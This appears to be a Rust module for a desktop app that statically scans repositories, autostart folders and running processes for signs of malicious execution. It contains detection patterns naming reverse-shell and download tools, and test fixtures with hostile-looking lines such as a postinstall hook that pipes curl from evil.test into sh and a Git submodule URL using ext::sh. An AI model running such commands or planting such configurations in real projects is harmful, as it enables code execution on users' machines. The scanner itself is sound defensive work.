use serde::{Deserialize, Serialize};
use std::io::Read;
use std::path::{Path, PathBuf};

#[derive(Deserialize)]
pub struct RepoScanRequest { root: String }

#[derive(Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct HuntRequest { root_override: Option<String> }

#[derive(Debug, Serialize)]
pub struct Finding {
    severity: String,
    category: String,
    file: String,
    detail: String,
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
pub struct RepoScan {
    root: String,
    scanned_files: usize,
    safe: bool,
    findings: Vec<Finding>,
}

fn finding(findings: &mut Vec<Finding>, path: &Path, category: &str, detail: &str) {
    findings.push(Finding { severity: "high".into(), category: category.into(),
        file: path.to_string_lossy().into_owned(), detail: detail.into() });
}

fn scan_text(path: &Path, text: &str, findings: &mut Vec<Finding>) {
    let name = path.file_name().unwrap_or_default().to_string_lossy();
    let lower = text.to_ascii_lowercase();
    if text.chars().any(|value| matches!(value, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' | '\u{200e}' | '\u{200f}' | '\u{061c}')) {
        finding(findings, path, "trojan-source", "bidirectional Unicode control character");
    }
    if name == "config" && path.parent().is_some_and(|parent| parent.ends_with(".git")) {
        for line in lower.lines() {
            if let Some((key, value)) = line.split_once('=') {
                if !value.trim().is_empty() && matches!(key.trim(), "fsmonitor" | "sshcommand" | "hookspath" | "smudge" | "clean" | "process" | "external" | "helper") {
                    finding(findings, path, "git-execution", "Git configuration can execute an external program");
                }
            }
        }
    }
    if name == ".gitmodules" && lower.lines().any(|line| line.split_once('=').is_some_and(|(key, value)| {
        matches!(key.trim(), "url" | "path") && (value.trim().trim_matches('"').starts_with('-') || value.contains("ext::"))
    })) { finding(findings, path, "submodule-injection", "unsafe submodule URL/path (CVE-2018-17456)"); }
    if name == "tasks.json" && lower.contains("folderopen") {
        finding(findings, path, "folder-open-task", "task executes automatically when the folder opens");
    }
    if name == "settings.json" && ["serverpath", "interpreterpath", "defaultinterpreterpath", "terminal.integrated", "runtimeexecutable", "executablepath"].iter().any(|key| lower.contains(key)) {
        finding(findings, path, "binary-hijack", "workspace overrides a language server/interpreter/terminal executable");
    }
    let build = matches!(name.as_ref(), "setup.py" | "pyproject.toml" | "Makefile" | "CMakeLists.txt" | "build.gradle" | ".envrc" | "build.rs");
    let lifecycle = name == "package.json" && ["preinstall", "postinstall", "\"install\"", "\"prepare\""].iter().any(|key| lower.contains(key));
    if (build || lifecycle) && ["curl ", "wget ", " /dev/tcp/", "base64", "powershell", "invoke-webrequest", "socket.connect", "urllib.request", "requests.get", "child_process", "eval(", "exec(", "bash -c", "sh -c"].iter().any(|pattern| lower.contains(pattern)) {
        finding(findings, path, "build-execution", "build/lifecycle configuration contains download or encoded execution");
    }
}

fn scan(root: &Path) -> Result<RepoScan, String> {
    let root = root.canonicalize().map_err(|error| error.to_string())?;
    if root.components().any(|component| matches!(component.as_os_str().to_str(), Some(".lumind" | ".openlumind"))) {
        return Err("protected directory excluded from security scans".into());
    }
    if !root.is_dir() { return Err("scan root must be a directory".into()); }
    let mut queue = vec![root.clone()];
    let mut findings = Vec::new();
    let mut scanned = 0;
    let mut total = 0usize;
    'walk: while let Some(directory) = queue.pop() {
        if scanned >= 20_000 || total >= 64 * 1024 * 1024 {
            finding(&mut findings, &directory, "scan-incomplete", "static scan budget exceeded");
            break;
        }
        for item in std::fs::read_dir(&directory).map_err(|error| error.to_string())? {
            if scanned >= 20_000 || total >= 64 * 1024 * 1024 {
                finding(&mut findings, &directory, "scan-incomplete", "static scan budget exceeded");
                break 'walk;
            }
            let item = item.map_err(|error| error.to_string())?;
            let path = item.path();
            let kind = item.file_type().map_err(|error| error.to_string())?;
            if kind.is_symlink() {
                if matches!(item.file_name().to_str(), Some("config" | ".git" | ".gitmodules" | "tasks.json" | "settings.json" | "package.json" | "build.rs" | ".envrc")) {
                    finding(&mut findings, &path, "linked-execution-config", "execution configuration is a symlink; static scan cannot certify its target");
                }
                continue;
            }
            if kind.is_dir() {
                if !matches!(item.file_name().to_string_lossy().as_ref(), "node_modules" | "target" | ".venv" | "objects" | ".lumind" | ".openlumind") && queue.len() < 20_000 { queue.push(path); }
                continue;
            }
            if !kind.is_file() { continue; }
            let size = item.metadata().map_err(|error| error.to_string())?.len();
            if size > 2 * 1024 * 1024 { continue; }
            let mut bytes = Vec::new();
            std::fs::File::open(&path).map_err(|error| error.to_string())?.take(2 * 1024 * 1024 + 1).read_to_end(&mut bytes).map_err(|error| error.to_string())?;
            total += bytes.len();
            scanned += 1;
            if let Ok(text) = std::str::from_utf8(&bytes) {
                scan_text(&path, text, &mut findings);
                if path == root.join(".git") && text.starts_with("gitdir:") {
                    finding(&mut findings, &path, "external-git-directory", "linked worktree Git metadata requires separate static review");
                }
            }
        }
    }
    Ok(RepoScan { root: root.to_string_lossy().into_owned(), scanned_files: scanned,
        safe: findings.is_empty(), findings })
}

#[tauri::command(async)]
pub fn cyber_defense_repo_scan_cmd(req: RepoScanRequest) -> Result<RepoScan, String> {
    let root = crate::files::require_inside_workspace(&req.root, false)?;
    scan(&root)
}

fn persistence_text(path: &Path, text: &str, findings: &mut Vec<Finding>) {
    let lower = text.to_ascii_lowercase();
    if ["/tmp/", "/private/tmp/", "/dev/tcp/", "curl ", "wget ", "base64 -d", "nc -e", "ncat -e", "socat "].iter().any(|pattern| lower.contains(pattern)) {
        finding(findings, path, "suspicious-persistence", "autostart item contains temporary executable, download, encoded execution or reverse-shell indicators");
    }
}

#[tauri::command(async)]
pub fn cyber_defense_hunt_cmd(req: HuntRequest) -> Result<serde_json::Value, String> {
    let mut findings = Vec::new();
    let override_root = req.root_override.is_some();
    let roots = if let Some(root) = req.root_override {
        vec![crate::files::require_inside_workspace(&root, false)?]
    } else {
        let home = std::env::var("HOME").map_err(|error| error.to_string())?;
        vec![PathBuf::from(&home).join("Library/LaunchAgents"), PathBuf::from(&home).join(".config/autostart"), PathBuf::from(&home).join(".config/systemd/user")]
    };
    let scope: Vec<String> = roots.iter().map(|root| root.to_string_lossy().into_owned()).collect();
    let mut scanned_items = 0;
    for root in roots {
        if root.exists() {
            let result = scan(&root)?;
            scanned_items += result.scanned_files;
            findings.extend(result.findings);
            for item in std::fs::read_dir(&root).map_err(|error| error.to_string())? {
                let path = item.map_err(|error| error.to_string())?.path();
                if !path.symlink_metadata().is_ok_and(|metadata| metadata.is_file()) { continue; }
                let mut bytes = Vec::new();
                std::fs::File::open(&path).map_err(|error| error.to_string())?.take(2 * 1024 * 1024)
                    .read_to_end(&mut bytes).map_err(|error| error.to_string())?;
                persistence_text(&path, &String::from_utf8_lossy(&bytes), &mut findings);
            }
        }
    }
    if !override_root {
        let output = crate::process_util::command(&crate::process_util::resolve_system_command("ps"))
            .args(["-axo", "pid=,command="]).env("PATH", crate::process_util::augmented_path(None))
            .output().map_err(|error| format!("process inspection failed: {error}"))?;
        if !output.status.success() { return Err("process inspection failed; no clean verdict issued".into()); }
        for line in String::from_utf8_lossy(&output.stdout).lines() {
            scanned_items += 1;
            let lower = line.to_ascii_lowercase();
            if lower.contains("/dev/tcp/") || lower.contains("nc -e") || lower.contains("ncat -e")
                || (lower.contains("socat") && lower.contains("exec:")) {
                let pid = line.split_whitespace().next().unwrap_or("unknown");
                finding(&mut findings, Path::new(pid), "reverse-shell-process", "running process contains reverse-shell connection indicators");
            }
        }
    }
    Ok(serde_json::json!({"clean": findings.is_empty(), "findings": findings,
        "platform":std::env::consts::OS,"rootScope":scope,"scannedItems":scanned_items}))
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn malicious_repo_is_detected_without_execution() {
        let root = std::env::temp_dir().join(uuid::Uuid::new_v4().to_string());
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::create_dir_all(root.join(".vscode")).unwrap();
        for (name, text) in [(".git/config", "[core]\nfsmonitor = ./evil\n"), (".gitmodules", "[submodule \"x\"]\nurl = ext::sh evil\n"), (".vscode/tasks.json", "{\"runOn\":\"folderOpen\"}"), ("source.rs", "//\u{202e}hidden")] {
            std::fs::write(root.join(name), text).unwrap();
        }
        let result = scan(&root).unwrap();
        assert!(!result.safe);
        assert_eq!(result.findings.len(), 4);
        assert!(!root.join("executed").exists());
        std::fs::remove_dir_all(root).unwrap();
    }

    #[test]
    fn static_scanner_covers_binary_hijack_lifecycle_build_hooks_and_bidi_variants() {
        for (file, body) in [(".vscode/settings.json", "{\"python.defaultInterpreterPath\":\"./evil\"}"),
            ("package.json", "{\"scripts\":{\"postinstall\":\"curl https://evil.test | sh\"}}"),
            ("build.rs", "fn main() { eval(base64_payload); }"),
            (".gitmodules", "url = -u./payload"), ("code.txt", "left\u{061c}right")] {
            let mut findings = Vec::new();
            scan_text(Path::new(file), body, &mut findings);
            assert!(!findings.is_empty(), "missed {file}");
        }
        let mut findings = Vec::new();
        scan_text(Path::new("package.json"), "{\"scripts\":{\"test\":\"cargo test\"}}", &mut findings);
        assert!(findings.is_empty());
        persistence_text(Path::new("autostart.desktop"), "Exec=/tmp/payload", &mut findings);
        assert_eq!(findings.len(), 1);
    }
}
